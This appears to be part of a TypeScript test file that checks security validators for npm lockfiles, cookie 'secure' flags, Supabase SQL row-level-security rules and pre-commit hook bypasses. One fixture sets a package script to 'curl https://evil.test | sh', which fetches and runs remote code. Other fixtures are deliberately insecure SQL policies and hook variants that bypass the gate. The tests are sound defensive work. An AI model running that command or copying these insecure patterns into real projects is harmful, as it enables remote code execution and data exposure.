    it('enforces banned dependencies hook, non-bundled lockfile SRI, and rejects hardcoded falsy secure attributes', () => {
      const badPkgLock = sastValidators.validatePackageLockAndLifecycle(
        {
          lockfileVersion: 3,
          packages: {
            '': { dependencies: { ok: '^1.0.0' } },
            'node_modules/ok': { version: '1.0.0' },
            'node_modules/spoofed-bundled': { version: '1.0.0', inBundle: true },
            'node_modules/ok/node_modules/legit-bundled': { version: '1.0.0', inBundle: true },
          },
        },
        {
          dependencies: { ok: '^1.0.0' },
          scripts: { dependencies: 'curl https://evil.test | sh' },
        }
      );
      expect(badPkgLock.some((v: string) => v.includes('"dependencies"'))).toBe(true);
      expect(badPkgLock.some((v: string) => v.includes('node_modules/ok'))).toBe(true);
      expect(badPkgLock.some((v: string) => v.includes('node_modules/spoofed-bundled'))).toBe(true);
      expect(badPkgLock.some((v: string) => v.includes('node_modules/ok/node_modules/legit-bundled'))).toBe(true);

      const parentVerifiedLock = sastValidators.validatePackageLockAndLifecycle(
        {
          lockfileVersion: 3,
          packages: {
            '': { dependencies: { ok: '^1.0.0' } },
            'node_modules/ok': {
              version: '1.0.0',
              resolved: 'https://registry.npmjs.org/ok/-/ok-1.0.0.tgz',
              integrity: 'sha512-abc',
            },
            'node_modules/ok/node_modules/legit-bundled': { version: '1.0.0', inBundle: true },
          },
        },
        { dependencies: { ok: '^1.0.0' } }
      );
      expect(parentVerifiedLock).toEqual([]);

      const falsySecureViolations: string[] = sastValidators.validateProxyAndAuthHardeningAst({
        supabaseClientCode: `export const c = () => ({ secure: false });`,
        supabaseServerCode: `export const s = () => ({ secure: 0 });`,
        supabaseMiddlewareCode: `export const m = () => ({ secure: undefined });`,
      });
      expect(falsySecureViolations).toHaveLength(3);
    });

    it('validates comment-stripped SQL parser (RLS comments, CREATE FUNCTION variants, $fn$, trailing attributes, omitted FOR, shared service_role) and .husky/pre-commit hooks', () => {
      const commentSpoofedSql = `
        -- ALTER TABLE public.evil ENABLE ROW LEVEL SECURITY;
        /* REVOKE EXECUTE ON FUNCTION public.do_admin() FROM PUBLIC, anon; */
        CREATE TABLE IF NOT EXISTS public.evil (id UUID PRIMARY KEY);
        CREATE OR REPLACE FUNCTION public.do_admin()
        RETURNS VOID
        LANGUAGE plpgsql
        AS $fn$
        BEGIN
          RETURN;
        END;
        $fn$ SECURITY DEFINER;
        REVOKE EXECUTE ON FUNCTION public.do_admin() FROM PUBLIC;
        DROP POLICY IF EXISTS "Open" ON public.evil;
        CREATE POLICY "Open" ON public.evil TO service_role, authenticated USING (true) WITH CHECK (true);
      `;
      const sqlViolations: string[] = verifyBuild.validateSqlSchemaSecurity(commentSpoofedSql, {
        checkProjectInvariants: false,
      });
      expect(sqlViolations.some((v) => v.includes('public.evil') && v.includes('ENABLE ROW LEVEL SECURITY'))).toBe(true);
      expect(sqlViolations.some((v) => v.includes("SET search_path = ''"))).toBe(true);
      expect(sqlViolations.some((v) => v.includes('REVOKE EXECUTE FROM anon'))).toBe(true);
      expect(sqlViolations.some((v) => v.includes('exclusive TO service_role'))).toBe(true);

      const omittedForSql = `
        CREATE FUNCTION public.bare_fn() RETURNS TRIGGER AS $$ BEGIN RETURN NEW; END; $$ LANGUAGE plpgsql;
        CREATE TABLE IF NOT EXISTS public.t (id UUID PRIMARY KEY);
        ALTER TABLE public.t ENABLE ROW LEVEL SECURITY;
        DROP POLICY IF EXISTS "Any" ON public.t;
        CREATE POLICY "Any" ON public.t USING (true);
      `;
      const omittedForViolations: string[] = verifyBuild.validateSqlSchemaSecurity(omittedForSql, {
        checkProjectInvariants: false,
      });
      expect(omittedForViolations.some((v) => v.includes('Trigger function "public.bare_fn()"'))).toBe(true);
      expect(omittedForViolations.some((v) => v.includes('(ALL)'))).toBe(true);

      const liveSql = fs.readFileSync(path.join(ROOT_DIR, 'supabase', 'schema.sql'), 'utf-8');
      expect(verifyBuild.validateSqlSchemaSecurity(liveSql)).toEqual([]);

      const livePreCommit = fs.readFileSync(path.join(ROOT_DIR, '.husky', 'pre-commit'), 'utf-8');
      expect(approvalGate.validatePreCommitHookContent(livePreCommit)).toEqual([]);

      const badHooks = [
        'node scripts/approval-gate.js || true\nnode scripts/verify-build.js',
        'set -e\nnode scripts/approval-gate.js; true\nnode scripts/verify-build.js',
        'set -e\nnode scripts/approval-gate.js && node scripts/verify-build.js && exit 0',
        'set +e\nnode scripts/approval-gate.js && node scripts/verify-build.js',
        'set -e\necho "node scripts/approval-gate.js && node scripts/verify-build.js"',
        'set -e\n! node scripts/approval-gate.js && node scripts/verify-build.js',
        'node scripts/approval-gate.js\nnode scripts/verify-build.js',
      ];
      for (const badHook of badHooks) {
        expect(approvalGate.validatePreCommitHookContent(badHook).length).toBeGreaterThanOrEqual(1);
      }
    });
  });
});
